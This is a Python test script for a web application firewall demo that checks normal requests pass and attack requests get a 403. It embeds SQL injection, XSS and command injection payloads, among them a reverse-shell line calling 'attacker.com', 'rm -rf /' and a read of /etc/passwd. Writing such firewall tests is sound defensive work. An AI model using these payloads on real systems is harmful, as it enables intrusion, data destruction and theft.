#!/usr/bin/env python3
"""
WAF Demo Test Script — sends normal and attack requests to demonstrate WAF capabilities.
Usage: python test_waf.py [--url http://localhost:8000]
"""
import argparse
import json
import time
import requests

parser = argparse.ArgumentParser()
parser.add_argument("--url", default="http://localhost:8000", help="WAF gateway URL")
args = parser.parse_args()

BASE = args.url
PASS = "\033[92m✓\033[0m"
FAIL = "\033[91m✗\033[0m"
WARN = "\033[93m⚠\033[0m"


def send(method, path, **kwargs):
    try:
        resp = getattr(requests, method.lower())(f"{BASE}{path}", timeout=10, **kwargs)
        return resp
    except requests.exceptions.ConnectionError:
        print(f"  {FAIL} Connection refused — is the WAF running?")
        return None


def check(resp, expected_status, label):
    if resp is None:
        return
    icon = PASS if resp.status_code == expected_status else WARN
    print(f"  {icon} [{resp.status_code}] {label}")
    try:
        body = resp.json()
        if resp.status_code == 403:
            detail = body.get("detail", {})
            if isinstance(detail, dict):
                print(f"      Attack: {detail.get('attack_type')} | Confidence: {detail.get('confidence', 0):.2%}")
    except Exception:
        pass


print("\n" + "="*60)
print("  🛡️  AI-Powered WAF — Demo Test Suite")
print("="*60)

# --- Normal Requests ---
print("\n📗 Normal Requests (should be ALLOWED):")
check(send("GET", "/"), 200, "GET /")
check(send("GET", "/api/products"), 200, "GET /api/products")
check(send("GET", "/api/products?category=electronics"), 200, "GET /api/products?category=electronics")
check(send("POST", "/api/login", json={"username": "admin", "password": "demo123"}), 200, "POST /api/login (valid creds)")
check(send("POST", "/api/search", json={"query": "laptop"}), 200, "POST /api/search (normal query)")
check(send("GET", "/health"), 200, "GET /health")

time.sleep(0.5)

# --- SQL Injection ---
print("\n📕 SQL Injection Attacks (should be BLOCKED):")
check(send("GET", "/api/products?id=1 OR 1=1"), 403, "Classic OR 1=1")
check(send("GET", "/api/products?id=1; DROP TABLE users;--"), 403, "DROP TABLE injection")
check(send("GET", "/api/products?id=1 UNION SELECT * FROM users--"), 403, "UNION SELECT")
check(send("POST", "/api/login", json={"username": "admin'--", "password": "x"}), 403, "Auth bypass via comment")
check(send("GET", "/api/users?name=' OR 1=1 LIMIT 1--"), 403, "OR 1=1 with LIMIT")

time.sleep(0.5)

# --- XSS ---
print("\n📙 XSS Attacks (should be BLOCKED):")
check(send("GET", "/api/products?name=<script>alert('xss')</script>"), 403, "Script tag injection")
check(send("POST", "/api/search", json={"query": "<img src=x onerror=alert(1)>"}), 403, "IMG onerror XSS")
check(send("GET", "/page?ref=<svg onload=alert(document.cookie)>"), 403, "SVG onload XSS")
check(send("POST", "/api/search", json={"query": "<iframe src=javascript:alert(1)>"}), 403, "iframe javascript XSS")

time.sleep(0.5)

# --- Command Injection ---
print("\n📘 Command Injection Attacks (should be BLOCKED):")
check(send("GET", "/api/products?cmd=ls -la"), 403, "ls command")
check(send("POST", "/api/search", json={"query": "$(cat /etc/passwd)"}), 403, "Command substitution")
check(send("GET", "/api/products?host=127.0.0.1; rm -rf /"), 403, "Semicolon injection")
check(send("POST", "/api/search", json={"query": "| nc -e /bin/sh attacker.com 4444"}), 403, "Reverse shell")

time.sleep(0.5)

# --- WAF Management ---
print("\n🔧 WAF Management:")
resp = send("GET", "/_waf/status")
if resp and resp.status_code == 200:
    status = resp.json()
    print(f"  {PASS} WAF Status: {json.dumps(status, indent=4)}")

print("\n" + "="*60)
print("  Test complete! Check the dashboard at http://localhost:8501")
print("="*60 + "\n")
